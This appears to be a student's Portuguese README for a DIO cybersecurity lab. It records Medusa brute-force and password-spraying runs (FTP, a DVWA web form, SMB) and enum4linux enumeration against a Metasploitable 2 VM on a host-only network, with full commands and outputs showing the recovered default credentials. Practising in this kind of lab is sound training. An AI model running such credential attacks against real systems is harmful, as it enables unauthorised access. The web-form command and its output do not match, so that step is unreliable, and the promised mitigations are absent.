# desafio-medusa-Dio
teste de ataque em ambiente seguro 
vou Simular o Ataques de Força Bruta com Kali Linux e Medusa
imagens em anexo pois nao sei usar direito o github
<img width="1739" height="935" alt="Lista pequena" src="https://github.com/user-attachments/assets/a45cd381-cab5-405f-a6dc-09f9b60f754b" />
<img width="1739" height="935" alt="Descoberta de IP nmap" src="https://github.com/user-attachments/assets/b5920e6f-5cc8-40dd-99d8-4330dcadc23b" />
<img width="1739" height="935" alt="combinaçao de usuario e senha" src="https://github.com/user-attachments/assets/5e0b7406-a52c-4792-801c-afd33b15b9c2" />



Projeto  entregue como parte do desafio de Cibersegurança da DIO . 

O objetivo é simular cenários reais de auditoria e credenciais em um ambiente controlado. propor medidas eficazes de mitigação.![Uploading combinaçao de usuario e senha.png…]()




O ambiente simulado com  VirtualBox utilizando uma rede (Host-Only simulaçao) para garantir que nenhum tráfego malicioso saia da máquina hospedeira.



Kali Linux ip utilizado 192.168.56.101

Alvo: Metasploitable 2 ip utilizado 192.168.56.102

Ferramenta, Medusa, Nmap, Enum4linux, Burp Suite / Navegador firefox.



 Wordlists

Para validação rápida, foram criadas duas wordlists personalizadas (`users.txt` e `passwords.txt`) contendo credenciais padrão e senhas fracas conhecidas do ambiente alvo.



Cenários Executados

Força Bruta em FTP

Testamos a resistência do serviço `vsftpd` contra múltiplas tentativas simultâneas de autenticação.

Comandos

 ```bash

 medusa -h 192.168.56.102 -U users.txt -P passwords.txt -M ftp -t 4

 ```

Resposta 

└─$ medusa -h 192.168.56.102 -U users.txt -P passwords.txt -M ftp -t 4

Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>



2026-11-28 23:39:43 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (1 of 5, 0 complete) Password: 123456 (1 of 6 complete)

2026-11-28 23:39:43 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (1 of 5, 0 complete) Password: msfadmin (2 of 6 complete)

2026-11-28 23:39:43 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (1 of 5, 0 complete) Password: password (3 of 6 complete)

2026-11-28 23:39:43 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (1 of 5, 1 complete) Password: admin (4 of 6 complete)

2026-11-28 23:39:49 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (1 of 5, 1 complete) Password: toor (5 of 6 complete)

2026-11-28 23:39:49 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (2 of 5, 1 complete) Password: password (1 of 6 complete)

2026-11-28 23:39:49 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (2 of 5, 1 complete) Password: 123456 (2 of 6 complete)

2026-11-28 23:39:49 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (1 of 5, 1 complete) Password: service (6 of 6 complete)

2026-11-28 23:39:49 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (2 of 5, 1 complete) Password: msfadmin (3 of 6 complete)

2026-11-28 23:39:49 ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]

2026-11-28 23:39:56 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (2 of 5, 2 complete) Password: admin (4 of 6 complete)

2026-11-28 23:39:56 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (2 of 5, 2 complete) Password: service (5 of 6 complete)

2026-11-28 23:39:56 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (2 of 5, 2 complete) Password: toor (6 of 6 complete)

2026-11-28 23:39:56 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: user (3 of 5, 2 complete) Password: 123456 (1 of 6 complete)

2026-11-28 23:40:02 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: user (3 of 5, 2 complete) Password: password (2 of 6 complete)

2026-11-28 23:40:02 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: user (3 of 5, 2 complete) Password: admin (3 of 6 complete)

2026-11-28 23:40:02 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: user (3 of 5, 3 complete) Password: msfadmin (4 of 6 complete)

2026-11-28 23:40:03 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: user (3 of 5, 3 complete) Password: toor (5 of 6 complete)

2026-11-28 23:40:08 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: user (3 of 5, 3 complete) Password: service (6 of 6 complete)

2026-11-28 23:40:08 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: root (4 of 5, 3 complete) Password: 123456 (1 of 6 complete)

2026-11-28 23:40:08 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: root (4 of 5, 3 complete) Password: password (2 of 6 complete)

2026-11-28 23:40:08 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: root (4 of 5, 3 complete) Password: admin (3 of 6 complete)

2026-11-28 23:40:13 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: root (4 of 5, 4 complete) Password: msfadmin (4 of 6 complete)

2026-11-28 23:40:14 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: root (4 of 5, 4 complete) Password: toor (5 of 6 complete)

2026-11-28 23:40:14 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: service (5 of 5, 4 complete) Password: 123456 (1 of 6 complete)

2026-11-28 23:40:14 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: root (4 of 5, 4 complete) Password: service (6 of 6 complete)

2026-11-28 23:40:21 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: service (5 of 5, 4 complete) Password: password (2 of 6 complete)

2026-11-28 23:40:21 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: service (5 of 5, 4 complete) Password: service (3 of 6 complete)

2026-11-28 23:40:21 ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: service Password: service [SUCCESS]

2026-11-28 23:40:21 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: service (5 of 5, 5 complete) Password: admin (4 of 6 complete)

2026-11-28 23:40:21 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: service (5 of 5, 5 complete) Password: msfadmin (5 of 6 complete)

2026-11-28 23:40:21 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: service (5 of 5, 5 complete) Password: toor (6 of 6 complete)





 Após isso efetuar Ataque a Formulário Web (DVWA)

Simulando de preenchimento do módulo Brute Force do DVWA



Codigo utilizado



 medusa -h 192.168.56.102 -U users.txt -P passwords.txt -M web-form -m FORM:"/dvwa/login.php" -m DENY-SIGNAL:"Login failed" -m FORM-DATA:"post?username=&password=&Login=Login" -m COOKIE:"PHPSESSID=94fcecc8f4c69ea2c6b69263019d628d; security=low"\

 

resultado



Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>



GENERAL: Module parameter: FORM:/dvwa/vulnerabilities/brute/

GENERAL: Module parameter: DENY-SIGNAL:Username and/or password incorrect.

GENERAL: Module parameter: FORM-DATA:get?username=&password=&Login=Login

GENERAL: Module parameter: CUSTOM-HEADER:Cookie: PHPSESSID=94fcecc8f4c69ea2c6b69263019d628d; security=low

GENERAL: Parallel Hosts: 1 Parallel Logins: 1

GENERAL: Total Hosts: 1 

GENERAL: Total Users: 1

GENERAL: Total Passwords: 1

2026-11-28 23:47:05 ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (1 of 1, 0 complete) Password: password (1 of 1 complete)

2026-11-28 23:47:05 ACCOUNT FOUND: [web-form] Host: 192.168.56.102 User: admin Password: password [SUCCESS]

GENERAL: Medusa has finished.



em seguida 

 Enumeração e Password Spraying em SMB

Identificação usuários ativos seguida pelo teste de uma senha única em todas.



enumeração codigo  enum4linux -U 192.168.56.102



Resultados

Starting enum4linux v0.9.1 ( http://labs.portcullis.co.uk/application/enum4linux/ ) on Sat Nov 28 23:49:43 2026



 =========================================( Target Information )=========================================

                                                                                                           

Target ........... 192.168.56.102                                                                                           

RID Range ........ 500-550,1000-1050

Username ......... ''

Password ......... ''

Known Usernames .. administrator, guest, krbtgt, domain admins, root, bin, none





 ===========================( Enumerating Workgroup/Domain on 192.168.56.102 )===========================

                                                                                                           

                                                                                                           

[+] Got domain/workgroup name: WORKGROUP                                                                                       

                                                                                                           

                                                                                                           

 ==================================( Session Check on 192.168.56.102 )==================================

                                                                                                           

                                                                                                           

[+] Server 192.168.56.102 allows sessions using username '', password ''                                                                       

                                                                                                           

                                                                                                           

 ===============================( Getting domain SID for 192.168.56.102 )===============================

                                                                                                           

Domain Name: WORKGROUP                                                                                                

Domain Sid: (NULL SID)



[+] Can't determine if host is part of domain or part of a workgroup                                                                         

                                                                                                           

                                                                                                           

 ======================================( Users on 192.168.56.102 )======================================

                                                                                                           

index: 0x1 RID: 0x3f2 acb: 0x00000011 Account: games  Name: games   Desc: (null)                                                                 

index: 0x2 RID: 0x1f5 acb: 0x00000011 Account: nobody  Name: nobody  Desc: (null)

index: 0x3 RID: 0x4ba acb: 0x00000011 Account: bind   Name: (null)  Desc: (null)

index: 0x4 RID: 0x402 acb: 0x00000011 Account: proxy  Name: proxy   Desc: (null)

index: 0x5 RID: 0x4b4 acb: 0x00000011 Account: syslog  Name: (null)  Desc: (null)

index: 0x6 RID: 0xbba acb: 0x00000010 Account: user   Name: just a user,111,, Desc: (null)

index: 0x7 RID: 0x42a acb: 0x00000011 Account: www-data Name: www-data Desc: (null)

index: 0x8 RID: 0x3e8 acb: 0x00000011 Account: root   Name: root   Desc: (null)

index: 0x9 RID: 0x3fa acb: 0x00000011 Account: news   Name: news   Desc: (null)

index: 0xa RID: 0x4c0 acb: 0x00000011 Account: postgres Name: PostgreSQL administrator,,,    Desc: (null)

index: 0xb RID: 0x3ec acb: 0x00000011 Account: bin   Name: bin    Desc: (null)

index: 0xc RID: 0x3f8 acb: 0x00000011 Account: mail   Name: mail   Desc: (null)

index: 0xd RID: 0x4c6 acb: 0x00000011 Account: distccd Name: (null)  Desc: (null)

index: 0xe RID: 0x4ca acb: 0x00000011 Account: proftpd Name: (null)  Desc: (null)

index: 0xf RID: 0x4b2 acb: 0x00000011 Account: dhcp   Name: (null)  Desc: (null)

index: 0x10 RID: 0x3ea acb: 0x00000011 Account: daemon Name: daemon  Desc: (null)

index: 0x11 RID: 0x4b8 acb: 0x00000011 Account: sshd  Name: (null)  Desc: (null)

index: 0x12 RID: 0x3f4 acb: 0x00000011 Account: man   Name: man    Desc: (null)

index: 0x13 RID: 0x3f6 acb: 0x00000011 Account: lp   Name: lp    Desc: (null)

index: 0x14 RID: 0x4c2 acb: 0x00000011 Account: mysql  Name: MySQL Server,,,  Desc: (null)

index: 0x15 RID: 0x43a acb: 0x00000011 Account: gnats  Name: Gnats Bug-Reporting System (admin)    Desc: (null)

index: 0x16 RID: 0x4b0 acb: 0x00000011 Account: libuuid Name: (null)  Desc: (null)

index: 0x17 RID: 0x42c acb: 0x00000011 Account: backup Name: backup  Desc: (null)

index: 0x18 RID: 0xbb8 acb: 0x00000010 Account: msfadmin    Name: msfadmin,,,    Desc: (null)

index: 0x19 RID: 0x4c8 acb: 0x00000011 Account: telnetd Name: (null)  Desc: (null)

index: 0x1a RID: 0x3ee acb: 0x00000011 Account: sys   Name: sys    Desc: (null)

index: 0x1b RID: 0x4b6 acb: 0x00000011 Account: klog  Name: (null)  Desc: (null)

index: 0x1c RID: 0x4bc acb: 0x00000011 Account: postfix Name: (null)  Desc: (null)

index: 0x1d RID: 0xbbc acb: 0x00000011 Account: service Name: ,,,    Desc: (null)

index: 0x1e RID: 0x434 acb: 0x00000011 Account: list  Name: Mailing List Manager   Desc: (null)

index: 0x1f RID: 0x436 acb: 0x00000011 Account: irc   Name: ircd   Desc: (null)

index: 0x20 RID: 0x4be acb: 0x00000011 Account: ftp   Name: (null)  Desc: (null)

index: 0x21 RID: 0x4c4 acb: 0x00000011 Account: tomcat55    Name: (null)  Desc: (null)

index: 0x22 RID: 0x3f0 acb: 0x00000011 Account: sync  Name: sync   Desc: (null)

index: 0x23 RID: 0x3fc acb: 0x00000011 Account: uucp  Name: uucp   Desc: (null)



user:[games] rid:[0x3f2]

user:[nobody] rid:[0x1f5]

user:[bind] rid:[0x4ba]

user:[proxy] rid:[0x402]

user:[syslog] rid:[0x4b4]

user:[user] rid:[0xbba]

user:[www-data] rid:[0x42a]

user:[root] rid:[0x3e8]

user:[news] rid:[0x3fa]

user:[postgres] rid:[0x4c0]

user:[bin] rid:[0x3ec]

user:[mail] rid:[0x3f8]

user:[distccd] rid:[0x4c6]

user:[proftpd] rid:[0x4ca]

user:[dhcp] rid:[0x4b2]

user:[daemon] rid:[0x3ea]

user:[sshd] rid:[0x4b8]

user:[man] rid:[0x3f4]

user:[lp] rid:[0x3f6]

user:[mysql] rid:[0x4c2]

user:[gnats] rid:[0x43a]

user:[libuuid] rid:[0x4b0]

user:[backup] rid:[0x42c]

user:[msfadmin] rid:[0xbb8]

user:[telnetd] rid:[0x4c8]

user:[sys] rid:[0x3ee]

user:[klog] rid:[0x4b6]

user:[postfix] rid:[0x4bc]

user:[service] rid:[0xbbc]

user:[list] rid:[0x434]

user:[irc] rid:[0x436]

user:[ftp] rid:[0x4be]

user:[tomcat55] rid:[0x4c4]

user:[sync] rid:[0x3f0]

user:[uucp] rid:[0x3fc]

enum4linux complete on Sat Nov 28 23:49:44 2026



em seguida 

Ataque

 

 medusa -h 192.168.56.102 -U users.txt -p msfadmin -M smbnt

Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>



Resultado 

2026-11-28 23:53:11 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (1 of 5, 0 complete) Password: msfadmin (1 of 1 complete)

2026-11-28 23:53:11 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (2 of 5, 1 complete) Password: msfadmin (1 of 1 complete)

2026-11-28 23:53:11 ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]

2026-11-28 23:53:11 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: user (3 of 5, 2 complete) Password: msfadmin (1 of 1 complete)

2026-11-28 23:53:11 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: root (4 of 5, 3 complete) Password: msfadmin (1 of 1 complete)

2026-11-28 23:53:11 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: service (5 of 5, 4 complete) Password: msfadmin (1 of 1 complete)





